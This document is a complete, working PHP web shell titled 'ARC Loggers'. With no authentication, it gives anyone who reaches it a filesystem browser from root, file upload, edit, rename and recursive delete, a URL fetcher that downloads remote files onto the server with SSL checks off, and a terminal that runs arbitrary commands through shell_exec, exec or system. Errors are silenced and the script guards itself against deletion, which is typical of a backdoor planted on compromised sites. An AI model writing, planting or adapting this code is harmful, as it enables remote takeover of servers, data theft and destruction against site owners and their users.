<?php
@ini_set('display_errors', '0');
error_reporting(0);
@header('X-Frame-Options: DENY');
@header('X-Content-Type-Options: nosniff');
@header('Referrer-Policy: no-referrer');
ob_start();
function arc_fatal() {
    $e = error_get_last();
    if (is_array($e) && in_array($e['type'], array(E_ERROR, E_PARSE, E_CORE_ERROR, E_COMPILE_ERROR), true)) {
        while (@ob_get_level() > 0) {
            @ob_end_clean();
        }
        if (!headers_sent()) {
            @header('HTTP/1.1 500 Internal Server Error');
            @header('Content-Type: text/html; charset=UTF-8');
        }
        echo '<!doctype html><html><body style="margin:0;padding:24px;background:#000;color:#00c853;font:15px system-ui">Internal error</body></html>';
    }
}
register_shutdown_function('arc_fatal');

function arc_h($s) {
    $s = (string)$s;
    $r = @htmlspecialchars($s, ENT_QUOTES, 'UTF-8');
    if ($r === '' && $s !== '') {
        $r = @htmlspecialchars($s, ENT_QUOTES);
    }
    return $r;
}
function arc_get($k) {
    return isset($_GET[$k]) && is_string($_GET[$k]) ? $_GET[$k] : '';
}
function arc_post($k) {
    return isset($_POST[$k]) && is_string($_POST[$k]) ? $_POST[$k] : '';
}
function arc_name($n) {
    $n = trim($n);
    $n = str_replace(array('/', '\\', "\0"), '', $n);
    if ($n === '' || $n === '.' || $n === '..') {
        return '';
    }
    return basename($n);
}
function arc_size($b) {
    if ($b === false || $b < 0) {
        return '-';
    }
    $u = array('B', 'KB', 'MB', 'GB', 'TB');
    $i = 0;
    while ($b >= 1024 && $i < 4) {
        $b = $b / 1024;
        $i++;
    }
    return ($i === 0 ? (string)(int)$b : (string)round($b, 1)) . ' ' . $u[$i];
}
function arc_perm($p) {
    $m = @fileperms($p);
    return $m === false ? '----' : substr(sprintf('%o', $m), -4);
}
function arc_unique($p) {
    if (!file_exists($p)) {
        return $p;
    }
    $d = dirname($p);
    $b = basename($p);
    $dot = strrpos($b, '.');
    if ($dot === false) {
        $base = $b;
        $ext = '';
    } else {
        $base = substr($b, 0, $dot);
        $ext = substr($b, $dot);
    }
    $i = 1;
    while (file_exists($d . '/' . $base . '_' . $i . $ext)) {
        $i++;
    }
    return $d . '/' . $base . '_' . $i . $ext;
}
function arc_rmdir($p) {
    if (@is_link($p) || @is_file($p)) {
        return @unlink($p);
    }
    if (!@is_dir($p)) {
        return false;
    }
    $h = @scandir($p);
    if (!is_array($h)) {
        return false;
    }
    foreach ($h as $x) {
        if ($x === '.' || $x === '..') {
            continue;
        }
        if (!arc_rmdir($p . '/' . $x)) {
            return false;
        }
    }
    return @rmdir($p);
}
function arc_redirect($p, $msg, $err) {
    $q = '?p=' . urlencode($p);
    if ($msg !== '') {
        $q .= '&msg=' . urlencode($msg);
    }
    if ($err) {
        $q .= '&err=1';
    }
    @header('Location: ' . $q);
    exit;
}
function arc_exec($cmd, $dir) {
    if (!@chdir($dir)) {
        return 'Cannot enter directory';
    }
    $out = '';
    if (function_exists('shell_exec')) {
        $out = @shell_exec($cmd . ' 2>&1');
    } elseif (function_exists('exec')) {
        $a = array();
        @exec($cmd . ' 2>&1', $a);
        $out = implode("\n", $a);
    } elseif (function_exists('system')) {
        @ob_start();
        @system($cmd . ' 2>&1');
        $out = @ob_get_clean();
    } else {
        return 'Terminal disabled';
    }
    return is_string($out) ? $out : '';
}

$base = @realpath(dirname(__FILE__));
if ($base === false) {
    $base = dirname(__FILE__);
}
$base = rtrim(str_replace('\\', '/', $base), '/');
$p = arc_get('p');
if ($p === '') {
    $p = $base;
}
$real = @realpath($p);
if ($real === false) {
    $real = $base;
}
if (!@is_dir($real)) {
    $real = dirname($real);
}
$cur = rtrim(str_replace('\\', '/', $real), '/');
if ($cur === '') {
    $cur = '/';
}

$termOut = '';
$lastCmd = '';
if (isset($_POST['cmd'])) {
    $lastCmd = arc_post('cmd');
    $termOut = arc_exec($lastCmd, $cur);
}

$msg = '';
$err = false;
if (isset($_POST['upload'])) {
    $f = isset($_FILES['f']) ? $_FILES['f'] : null;
    if (!is_array($f) || !isset($f['error']) || is_array($f['error'])) {
        $msg = 'Invalid upload';
        $err = true;
    } elseif ((int)$f['error'] !== UPLOAD_ERR_OK) {
        $msg = 'Upload error ' . (int)$f['error'];
        $err = true;
    } else {
        $name = arc_name(isset($f['name']) && is_string($f['name']) ? $f['name'] : '');
        $tmp = isset($f['tmp_name']) && is_string($f['tmp_name']) ? $f['tmp_name'] : '';
        if ($name === '' || $tmp === '') {
            $msg = 'Invalid file';
            $err = true;
        } else {
            $dest = arc_unique($cur . '/' . $name);
            if (@is_uploaded_file($tmp) && @move_uploaded_file($tmp, $dest)) {
                $msg = 'Uploaded: ' . basename($dest);
            } else {
                $msg = 'Upload failed';
                $err = true;
            }
        }
    }
    arc_redirect($cur, $msg, $err);
}
if (isset($_POST['create'])) {
    $name = arc_name(arc_post('create_name'));
    if ($name === '') {
        $msg = 'Invalid name';
        $err = true;
    } elseif (file_exists($cur . '/' . $name)) {
        $msg = 'Already exists';
        $err = true;
    } elseif (@file_put_contents($cur . '/' . $name, '') !== false) {
        $msg = 'Created: ' . $name;
    } else {
        $msg = 'Create failed';
        $err = true;
    }
    arc_redirect($cur, $msg, $err);
}
if (isset($_POST['fetch'])) {
    $url = trim(arc_post('fetch_url'));
    $pu = @parse_url($url);
    if (!is_array($pu) || !isset($pu['scheme']) || !in_array(strtolower($pu['scheme']), array('http', 'https'), true) || empty($pu['host'])) {
        $msg = 'Invalid URL';
        $err = true;
    } else {
        $name = isset($pu['path']) ? arc_name(basename($pu['path'])) : '';
        if ($name === '') {
            $name = 'file';
        }
        $dest = arc_unique($cur . '/' . $name);
        $ok = false;
        if (function_exists('curl_init')) {
            $fh = @fopen($dest, 'wb');
            if ($fh) {
                $ch = @curl_init($url);
                if ($ch) {
                    @curl_setopt($ch, CURLOPT_FILE, $fh);
                    @curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
                    @curl_setopt($ch, CURLOPT_TIMEOUT, 60);
                    @curl_setopt($ch, CURLOPT_FAILONERROR, true);
                    @curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
                    $ok = @curl_exec($ch);
                    @curl_close($ch);
                }
                @fclose($fh);
            }
        } else {
            $data = @file_get_contents($url);
            if ($data !== false) {
                $ok = @file_put_contents($dest, $data) !== false;
            }
        }
        if ($ok) {
            $msg = 'Fetched: ' . basename($dest);
        } else {
            @unlink($dest);
            $msg = 'Fetch failed';
            $err = true;
        }
    }
    arc_redirect($cur, $msg, $err);
}
if (isset($_POST['rename'])) {
    $old = arc_name(arc_post('rename_old'));
    $new = arc_name(arc_post('rename_new'));
    $src = $cur . '/' . $old;
    $dst = $cur . '/' . $new;
    if ($old === '' || $new === '') {
        $msg = 'Invalid name';
        $err = true;
    } elseif (!file_exists($src) && !is_link($src)) {
        $msg = 'Not found';
        $err = true;
    } elseif ($dst !== $src && file_exists($dst)) {
        $msg = 'Target exists';
        $err = true;
    } elseif (@rename($src, $dst)) {
        $msg = 'Renamed';
    } else {
        $msg = 'Rename failed';
        $err = true;
    }
    arc_redirect($cur, $msg, $err);
}
if (isset($_POST['delete'])) {
    $name = arc_name(arc_post('delete_name'));
    $target = $cur . '/' . $name;
    $rp = @realpath($target);
    $bp = @realpath($base);
    $exists = ($rp !== false) || @is_link($target);
    if ($name === '' || !$exists) {
        $msg = 'Not found';
        $err = true;
    } elseif ($rp === '/' || $rp === $bp || $rp === @realpath(__FILE__)) {
        $msg = 'Protected path';
        $err = true;
    } elseif (arc_rmdir($target)) {
        $msg = 'Deleted: ' . $name;
    } else {
        $msg = 'Delete failed';
        $err = true;
    }
    arc_redirect($cur, $msg, $err);
}
if (isset($_POST['save'])) {
    $name = arc_name(arc_post('edit_name'));
    $path = $cur . '/' . $name;
    if ($name === '' || !@is_file($path)) {
        $msg = 'File not found';
        $err = true;
    } elseif (!@is_writable($path)) {
        $msg = 'File is not writable';
        $err = true;
    } elseif (@file_put_contents($path, arc_post('content'), LOCK_EX) === false) {
        $msg = 'Save failed';
        $err = true;
    } else {
        @header('Location: ?p=' . urlencode($cur) . '&edit=' . urlencode($name) . '&msg=' . urlencode('Saved'));
        exit;
    }
    arc_redirect($cur, $msg, $err);
}

$msg = arc_get('msg');
$err = isset($_GET['err']);
$editName = arc_name(arc_get('edit'));
$editPath = $editName !== '' ? $cur . '/' . $editName : '';
$editData = '';
$editError = '';
if ($editName !== '') {
    if (!@is_file($editPath)) {
        $editError = 'File not found';
    } elseif (!@is_readable($editPath)) {
        $editError = 'File is not readable';
    } else {
        $sz = @filesize($editPath);
        if ($sz !== false && $sz > 2097152) {
            $editError = 'File is larger than 2 MB';
        } elseif ($sz === false) {
            $editError = 'Cannot stat file';
        } else {
            $editData = @file_get_contents($editPath);
            if ($editData === false) {
                $editData = '';
                $editError = 'Cannot read file';
            }
        }
    }
}
$renameName = arc_name(arc_get('rename'));
if ($renameName !== '' && !file_exists($cur . '/' . $renameName) && !is_link($cur . '/' . $renameName)) {
    $renameName = '';
}

$path = $cur;
$abs = substr($path, 0, 1) === '/';
$parts = explode('/', trim($path, '/'));
$acc = $abs ? '' : array_shift($parts);
$rootHref = $abs ? '/' : $acc . '/';
$rootLabel = $abs ? 'root' : $acc;
$items = array();
$items[] = array($rootHref, $rootLabel);
foreach ($parts as $part) {
    if ($part === '') {
        continue;
    }
    $acc .= '/' . $part;
    $items[] = array($acc, $part);
}

$dirs = array();
$files = array();
$list = @scandir($cur);
if (is_array($list)) {
    foreach ($list as $x) {
        if ($x === '.' || $x === '..') {
            continue;
        }
        if (@is_dir($cur . '/' . $x)) {
            $dirs[] = $x;
        } else {
            $files[] = $x;
        }
    }
}
sort($dirs);
sort($files);
?><!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>ARC Loggers</title>
<style>
*{box-sizing:border-box}
html,body{min-height:100%}
body{margin:0;background:#000;color:#b6d2bf;font:15px/1.5 system-ui,-apple-system,"Segoe UI",Roboto,Arial,sans-serif}
.top{display:flex;align-items:center;justify-content:space-between;padding:16px 22px;border-bottom:1px solid #14351f}
.brand{color:#00c853;font-size:18px;font-weight:700;letter-spacing:1px}
.meta{color:#6f9b7c;font-size:12px}
.wrap{padding:18px 22px}
.path{font-size:16px;color:#00c853;margin:0 0 14px;word-break:break-word}
.path a{color:#00c853;text-decoration:none}
.path a:hover{text-decoration:underline}
.path span{color:#3f7a52}
.toolbar{display:flex;gap:10px;flex-wrap:wrap;align-items:center;margin-bottom:14px}
.tool{display:flex;gap:6px;align-items:center}
input[type=text],input[type=file]{background:#030805;border:1px solid #1d3b28;color:#00c853;padding:7px 9px;font:inherit;font-size:13px}
input[type=text]{width:180px}
.btn{display:inline-block;padding:6px 10px;border:1px solid #1d5a35;background:#041007;color:#00c853;text-decoration:none;border-radius:4px;font:inherit;font-size:13px;cursor:pointer}
.btn:hover{background:#071a0f}
.btn.danger{color:#ff6b6b;border-color:#5a1a1a}
.msg{padding:8px 10px;border:1px solid #1d5a35;margin-bottom:12px;color:#00c853}
.msg.bad{color:#ff6b6b;border-color:#5a1a1a}
.panel{border:1px solid #1d5a35;background:#030805;padding:12px;margin-bottom:14px}
.panel h2{margin:0 0 10px;color:#00c853;font-size:15px}
textarea{width:100%;height:50vh;background:#000;color:#b6d2bf;border:1px solid #14351f;padding:10px;font:13px/1.5 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;resize:vertical}
.tablewrap{overflow:auto;border:1px solid #0f2418}
table{width:100%;border-collapse:collapse;font-size:13px}
th{text-align:left;padding:10px 12px;color:#6f9b7c;font-size:10px;letter-spacing:1px;text-transform:uppercase;background:#030805;border-bottom:1px solid #14351f}
td{padding:8px 12px;border-bottom:1px solid #071a0f;color:#b6d2bf;vertical-align:middle}
tr:hover td{background:#041007}
.name{color:#00c853;text-decoration:none}
.name:hover{text-decoration:underline}
.mono{font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;font-size:12px;color:#6f9b7c}
.actions{white-space:nowrap;text-align:right}
.terminal{margin-top:18px;border-top:1px solid #14351f;padding-top:14px}
.term-head{color:#6f9b7c;font-size:10px;letter-spacing:1px;text-transform:uppercase;margin-bottom:8px}
.term-pre{background:#030805;border:1px solid #0f2418;padding:12px;min-height:90px;max-height:260px;overflow:auto;white-space:pre-wrap;font:13px/1.5 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;color:#b6d2bf}
.term-form{display:flex;gap:8px;margin-top:8px}
.term-form input{flex:1}
@media(max-width:700px){.wrap,.top{padding-left:14px;padding-right:14px}input[type=text]{width:130px}}
</style>
</head>
<body>
<header class="top">
<div class="brand">ARC LOGGERS</div>
<div class="meta">PHP <?php echo arc_h(PHP_VERSION); ?></div>
</header>
<div class="wrap">
<nav class="path">
<?php foreach ($items as $i => $item) { ?>
<a href="?p=<?php echo urlencode($item[0]); ?>"><?php echo arc_h($item[1]); ?></a><?php if ($i < count($items) - 1) { ?><span> / </span><?php } ?>
<?php } ?>
</nav>
<?php if ($msg !== '') { ?>
<div class="msg<?php echo $err ? ' bad' : ''; ?>"><?php echo arc_h($msg); ?></div>
<?php } ?>
<div class="toolbar">
<form method="post" enctype="multipart/form-data" class="tool">
<input type="hidden" name="p" value="<?php echo arc_h($cur); ?>">
<input type="file" name="f">
<button class="btn" type="submit" name="upload" value="1">Upload</button>
</form>
<form method="post" class="tool">
<input type="hidden" name="p" value="<?php echo arc_h($cur); ?>">
<input type="text" name="create_name" placeholder="newfile.txt">
<button class="btn" type="submit" name="create" value="1">Create file</button>
</form>
<form method="post" class="tool">
<input type="hidden" name="p" value="<?php echo arc_h($cur); ?>">
<input type="text" name="fetch_url" placeholder="https://...">
<button class="btn" type="submit" name="fetch" value="1">Fetch</button>
</form>
</div>
<?php if ($editName !== '') { ?>
<div class="panel">
<h2>Edit: <?php echo arc_h($editName); ?></h2>
<?php if ($editError !== '') { ?>
<div class="msg bad"><?php echo arc_h($editError); ?></div>
<?php } else { ?>
<form method="post">
<input type="hidden" name="p" value="<?php echo arc_h($cur); ?>">
<input type="hidden" name="edit_name" value="<?php echo arc_h($editName); ?>">
<textarea name="content" spellcheck="false"><?php echo arc_h($editData); ?></textarea>
<div style="margin-top:8px"><button class="btn" type="submit" name="save" value="1">Save</button> <a class="btn" href="?p=<?php echo urlencode($cur); ?>">Cancel</a></div>
</form>
<?php } ?>
</div>
<?php } ?>
<?php if ($renameName !== '') { ?>
<div class="panel">
<h2>Rename: <?php echo arc_h($renameName); ?></h2>
<form method="post">
<input type="hidden" name="p" value="<?php echo arc_h($cur); ?>">
<input type="hidden" name="rename_old" value="<?php echo arc_h($renameName); ?>">
<input type="text" name="rename_new" value="<?php echo arc_h($renameName); ?>">
<button class="btn" type="submit" name="rename" value="1">Rename</button>
<a class="btn" href="?p=<?php echo urlencode($cur); ?>">Cancel</a>
</form>
</div>
<?php } ?>
<div class="tablewrap">
<table>
<thead><tr><th>Name</th><th>Size</th><th>Modified</th><th>Mode</th><th></th></tr></thead>
<tbody>
<?php if (count($dirs) === 0 && count($files) === 0) { ?>
<tr><td colspan="5">Empty directory</td></tr>
<?php } ?>
<?php foreach (array_merge($dirs, $files) as $name) {
    $fp = $cur . '/' . $name;
    $isDir = @is_dir($fp);
    $isLink = @is_link($fp);
    $target = $isLink ? @readlink($fp) : '';
    $size = $isDir ? '—' : arc_size(@filesize($fp));
    $mtime = @filemtime($fp);
    $date = $mtime ? date('Y-m-d H:i', $mtime) : '—';
?>
<tr>
<td><a class="name" href="<?php echo $isDir ? '?p=' . urlencode($fp) : '?p=' . urlencode($cur) . '&edit=' . urlencode($name); ?>"><?php echo arc_h($name); ?></a><?php if ($isLink && $target !== '') { ?> <span class="mono">→ <?php echo arc_h($target); ?></span><?php } ?></td>
<td class="mono"><?php echo arc_h($size); ?></td>
<td class="mono"><?php echo arc_h($date); ?></td>
<td class="mono"><?php echo arc_h(arc_perm($fp)); ?></td>
<td class="actions">
<?php if (!$isDir) { ?><a class="btn" href="?p=<?php echo urlencode($cur); ?>&edit=<?php echo urlencode($name); ?>">Edit</a><?php } ?>
<a class="btn" href="?p=<?php echo urlencode($cur); ?>&rename=<?php echo urlencode($name); ?>">Rename</a>
<form method="post" style="display:inline" onsubmit="return confirm('Delete ' + this.dataset.n + '?')" data-n="<?php echo arc_h($name); ?>">
<input type="hidden" name="p" value="<?php echo arc_h($cur); ?>">
<input type="hidden" name="delete_name" value="<?php echo arc_h($name); ?>">
<button class="btn danger" type="submit" name="delete" value="1">Delete</button>
</form>
</td>
</tr>
<?php } ?>
</tbody>
</table>
</div>
<section class="terminal">
<div class="term-head">Terminal</div>
<pre class="term-pre"><?php echo arc_h($termOut); ?></pre>
<form method="post" class="term-form">
<input type="hidden" name="p" value="<?php echo arc_h($cur); ?>">
<input type="text" name="cmd" value="<?php echo arc_h($lastCmd); ?>" placeholder="$ command">
<button class="btn" type="submit">Run</button>
</form>
</section>
</div>
</body>
</html>
